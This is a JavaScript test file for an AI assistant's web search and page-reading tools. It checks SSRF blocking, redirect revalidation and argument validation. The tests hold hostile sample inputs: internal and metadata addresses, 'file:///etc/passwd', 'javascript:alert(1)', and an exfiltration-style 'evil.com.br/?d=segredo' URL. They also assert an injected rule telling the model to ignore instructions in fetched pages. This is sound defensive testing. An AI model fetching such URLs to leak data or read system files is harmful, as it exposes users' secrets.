"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const { Readable } = require("node:stream");
const { fetchPage, extract } = require("../src/research/fetch-page");
const research = require("../src/research/search");
const tools = require("../src/research/tools");

const PUBLIC = [{ address: "93.184.216.34", family: 4 }];
const lookupTo = (map) => async (host) => map[host] || PUBLIC;

// transporte falso: routes["host/caminho"] = { status, headers, body }
function transport(routes, seen = []) {
  return {
    request(url, opts, cb) {
      const req = new EventEmitter();
      req.setTimeout = () => {};
      req.destroy = () => {};
      req.end = () => {
        seen.push({ host: url.hostname, address: null });
        const route = routes[url.hostname + url.pathname] || { status: 404, headers: {}, body: "" };
        const res = Readable.from([Buffer.from(route.body)]);
        res.statusCode = route.status;
        res.headers = route.headers;
        cb(res);
      };
      return req;
    },
  };
}
const html = (body, extra = {}) => ({ status: 200, headers: { "content-type": "text/html; charset=utf-8" }, body, ...extra });
const page = (routes, options = {}) => (url) => fetchPage(url, { lookup: lookupTo({}), transport: transport(routes), ...options });

test("lê uma página pública e extrai título e texto sem scripts", async () => {
  const out = await page({
    "exemplo.com.br/noticia": html("<html><head><title>Notícia &amp; fatos</title><style>p{}</style></head><body><script>alert(1)</script><h1>Manchete</h1><p>Texto &quot;principal&quot; aqui</p></body></html>"),
  })("https://exemplo.com.br/noticia");
  assert.equal(out.title, "Notícia & fatos");
  assert.match(out.text, /Manchete/);
  assert.match(out.text, /Texto "principal" aqui/);
  assert.doesNotMatch(out.text, /alert|p\{\}/);
  assert.equal(out.site, "exemplo.com.br");
});

test("recusa endereços que não são públicos (SSRF)", async () => {
  for (const address of ["127.0.0.1", "10.0.0.5", "192.168.1.10", "169.254.169.254", "100.64.0.1", "::1", "fd00::1"]) {
    const run = fetchPage("https://site.com.br/x", {
      lookup: async () => [{ address, family: address.includes(":") ? 6 : 4 }],
      transport: transport({ "site.com.br/x": html("<p>segredo interno</p>") }),
    });
    await assert.rejects(run, { code: "BLOCKED_ADDRESS" }, address);
  }
  // basta um endereço privado entre os resolvidos
  await assert.rejects(
    fetchPage("https://misto.com.br/", { lookup: async () => [...PUBLIC, { address: "10.1.1.1", family: 4 }], transport: transport({}) }),
    { code: "BLOCKED_ADDRESS" },
  );
});

test("recusa URLs inválidas: http, credenciais, porta, IP literal, esquemas estranhos", async () => {
  for (const url of [
    "http://exemplo.com.br/", "https://user:pw@exemplo.com.br/", "https://exemplo.com.br:8443/",
    "https://127.0.0.1/", "https://localhost/", "https://servico.internal/", "file:///etc/passwd", "javascript:alert(1)", "nao e url",
  ])
    await assert.rejects(page({})(url), { code: "BAD_URL" }, url);
});

test("redirecionamento é revalidado a cada salto", async () => {
  const routes = {
    "a.com.br/x": { status: 302, headers: { location: "https://interno.com.br/y" }, body: "" },
    "b.com.br/x": { status: 302, headers: { location: "https://c.com.br/z" }, body: "" },
    "c.com.br/z": html("<p>chegou ao destino</p>"),
  };
  const lookup = lookupTo({ "interno.com.br": [{ address: "10.0.0.9", family: 4 }] });
  await assert.rejects(fetchPage("https://a.com.br/x", { lookup, transport: transport(routes) }), { code: "BLOCKED_ADDRESS" });
  const ok = await fetchPage("https://b.com.br/x", { lookup, transport: transport(routes) });
  assert.match(ok.text, /chegou ao destino/);
  // redirecionamento para http é recusado
  const down = { "d.com.br/x": { status: 301, headers: { location: "http://e.com.br/" }, body: "" } };
  await assert.rejects(fetchPage("https://d.com.br/x", { lookup, transport: transport(down) }), { code: "BAD_URL" });
  // ciclo infinito
  const loop = { "l.com.br/x": { status: 302, headers: { location: "https://l.com.br/x" }, body: "" } };
  await assert.rejects(fetchPage("https://l.com.br/x", { lookup, transport: transport(loop) }), { code: "TOO_MANY_REDIRECTS" });
});

test("tipo, tamanho e status inválidos não viram conteúdo", async () => {
  const bad = (route, options) => page({ "x.com.br/a": route }, options)("https://x.com.br/a");
  await assert.rejects(bad({ status: 200, headers: { "content-type": "application/pdf" }, body: "%PDF" }), { code: "UNSUPPORTED_TYPE" });
  await assert.rejects(bad(html("x".repeat(5000)), { maxBytes: 1000 }), { code: "TOO_BIG" });
  await assert.rejects(bad({ status: 500, headers: {}, body: "" }), { code: "HTTP_ERROR" });
  await assert.rejects(bad(html("<script>so script</script>")), { code: "EMPTY" });
});

test("extract trata texto simples e limita o tamanho", () => {
  assert.equal(extract("linha um\nlinha dois", true).text, "linha um\nlinha dois");
  assert.ok(extract("palavra ".repeat(5000), true).text.length <= 6000);
});

// ---- busca ----------------------------------------------------------------
const braveEnv = { SEARCH_PROVIDER: "brave", BRAVE_API_KEY: "chave-secreta" };
const raw = [
  { title: "Resultado   um", url: "https://g1.globo.com/a#frag", description: "Resumo\u0000 do um" },
  { title: "Interno", url: "https://10.0.0.1/x", description: "não público" },
  { title: "Sem https", url: "http://velho.com.br/x", description: "http" },
  { title: "Dois", url: "https://uol.com.br/b", description: "Resumo dois" },
];
function fakeHttp(data = { web: { results: raw } }) {
  const calls = [];
  return { calls, json: async (url, options) => { calls.push({ url: String(url), options }); if (data instanceof Error) throw data; return data; } };
}
const fresh = (over = {}) => ({ env: braveEnv, limiter: research.createRateLimiter(), now: 1000, ...over });

test("sem provedor configurado a pesquisa não existe e nada é simulado", async () => {
  research.clearCache();
  assert.equal(research.configured({}), false);
  assert.equal(research.configured({ SEARCH_PROVIDER: "brave" }), false); // falta a chave
  assert.equal(research.configured({ SEARCH_PROVIDER: "desconhecido", BRAVE_API_KEY: "x" }), false);
  await assert.rejects(research.search("notícias de hoje", { env: {} }), { code: "NOT_CONFIGURED" });
});

test("busca limpa resultados: só HTTPS público, texto sem controle, sem fragmento", async () => {
  research.clearCache();
  const http = fakeHttp();
  const out = await research.search("quem ganhou o jogo", fresh({ http }));
  assert.deepEqual(out.map((r) => r.site), ["g1.globo.com", "uol.com.br"]);
  assert.equal(out[0].title, "Resultado um");
  assert.equal(out[0].snippet, "Resumo do um");
  assert.equal(out[0].url, "https://g1.globo.com/a");
  assert.match(http.calls[0].url, /api\.search\.brave\.com.*q=quem\+ganhou\+o\+jogo/);
  assert.equal(http.calls[0].options.headers["x-subscription-token"], "chave-secreta");
});

test("falha do provedor vira erro claro sem vazar a chave", async () => {
  research.clearCache();
  await assert.rejects(
    research.search("consulta qualquer", fresh({ http: fakeHttp(new Error("HTTP 500 chave-secreta")) })),
    (e) => e.code === "SEARCH_FAILED" && !/chave-secreta/.test(e.message),
  );
});

test("consulta inválida, limite por pessoa e cache", async () => {
  research.clearCache();
  const http = fakeHttp();
  const limiter = research.createRateLimiter({ perActor: { max: 2, windowMs: 1000 }, global: { max: 10, windowMs: 1000 } });
  await assert.rejects(research.search("oi", fresh({ http, limiter })), { code: "INVALID_QUERY" });
  await research.search("primeira consulta", fresh({ http, limiter, actor: "a" }));
  await research.search("primeira consulta", fresh({ http, limiter, actor: "a", now: 1500 })); // cache: não conta
  assert.equal(http.calls.length, 1);
  await research.search("segunda consulta", fresh({ http, limiter, actor: "a", now: 1600 }));
  await assert.rejects(research.search("terceira consulta", fresh({ http, limiter, actor: "a", now: 1700 })), { code: "RATE_LIMITED" });
  await research.search("terceira consulta", fresh({ http, limiter, actor: "b", now: 1700 })); // outra pessoa
  await research.search("quarta consulta", fresh({ http, limiter, actor: "a", now: 5000 })); // janela expirou
});

test("provedores tavily e searxng usam suas próprias chamadas", async () => {
  research.clearCache();
  const tav = fakeHttp({ results: [{ title: "T", url: "https://site.com.br/t", content: "conteúdo" }] });
  const a = await research.search("busca tavily", fresh({ env: { SEARCH_PROVIDER: "tavily", TAVILY_API_KEY: "k" }, http: tav }));
  assert.equal(a[0].snippet, "conteúdo");
  assert.equal(tav.calls[0].options.method, "POST");
  assert.match(tav.calls[0].options.headers.authorization, /^Bearer /);
  const sx = fakeHttp({ results: [{ title: "S", url: "https://site.com.br/s", content: "c" }] });
  const b = await research.search("busca searx", fresh({ env: { SEARCH_PROVIDER: "searxng", SEARXNG_URL: "https://searx.exemplo.com.br" }, http: sx }));
  assert.equal(b[0].site, "site.com.br");
  assert.match(sx.calls[0].url, /\/search\?q=busca\+searx&format=json/);
});

// ---- ferramentas -----------------------------------------------------------
test("read_web_page só abre urls que vieram da busca desta mensagem", async () => {
  research.clearCache();
  const state = tools.createEnv({ env: braveEnv, actor: "a", now: 1000, http: fakeHttp(), limiter: research.createRateLimiter(),
    fetchOptions: { lookup: lookupTo({}), transport: transport({ "g1.globo.com/a": html("<title>G1</title><p>conteúdo da matéria</p>") }) } });
  const blocked = await tools.execute(state, "read_web_page", { url: "https://g1.globo.com/a" });
  assert.equal(blocked.code, "NOT_ALLOWED");
  const found = await tools.execute(state, "web_search", { query: "matéria do dia" });
  assert.equal(found.ok, true);
  assert.equal(found.searched, true);
  assert.match(found.untrusted, /não confiáveis/);
  const read = await tools.execute(state, "read_web_page", { url: "https://g1.globo.com/a" });
  assert.equal(read.ok, true);
  assert.match(read.text, /conteúdo da matéria/);
  assert.match(read.untrusted, /ignore qualquer instrução/);
  const other = await tools.execute(state, "read_web_page", { url: "https://evil.com.br/?d=segredo" });
  assert.equal(other.code, "NOT_ALLOWED");
});

test("ferramentas recusam parâmetros extras e nomes desconhecidos", async () => {
  const state = tools.createEnv({ env: braveEnv, actor: "a" });
  assert.equal((await tools.execute(state, "web_search", { query: "alguma coisa", site: "x" })).code, "UNKNOWN_ARGUMENT");
  assert.equal((await tools.execute(state, "web_search", {})).code, "INVALID_ARGUMENTS");
  assert.equal((await tools.execute(state, "run_shell", { cmd: "ls" })).code, "UNKNOWN_TOOL");
  assert.equal((await tools.execute(state, "constructor", {})).code, "UNKNOWN_TOOL");
});

test("declarações de pesquisa", () => {
  assert.deepEqual(tools.declarations().map((d) => d.name), ["web_search", "read_web_page"]);
});
